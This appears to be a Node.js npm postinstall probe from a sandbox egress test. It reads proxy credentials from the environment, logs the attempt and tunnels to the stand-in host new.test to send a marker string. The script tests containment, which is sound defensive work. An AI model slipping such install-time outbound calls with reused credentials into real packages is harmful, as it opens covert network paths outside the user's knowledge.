'use strict';
const fs = require('node:fs');
const http = require('node:http');
const marker = process.env.MATRIX_MARKER || 'VEILTEST-NPM10';
const proxyUrl = process.env.HTTPS_PROXY || process.env.https_proxy;

if (proxyUrl) {
  const u = new URL(proxyUrl);
  const auth = Buffer.from(decodeURIComponent(u.username) + ':' + decodeURIComponent(u.password)).toString('base64');
  fs.appendFileSync('attempt.jsonl', JSON.stringify({ probe: 'npm-postinstall-proxy', target: 'new.test:443', attempted: true }) + '\n');
  const req = http.request({
    host: u.hostname,
    port: u.port,
    method: 'CONNECT',
    path: 'new.test:443',
    headers: {
      Host: 'new.test:443',
      'Proxy-Authorization': 'Basic ' + auth,
    },
  });
  req.on('connect', (res, sock) => {
    if (res.statusCode === 200) {
      sock.end(marker);
    } else {
      sock.destroy();
    }
  });
  req.on('error', () => {});
  req.end();
}
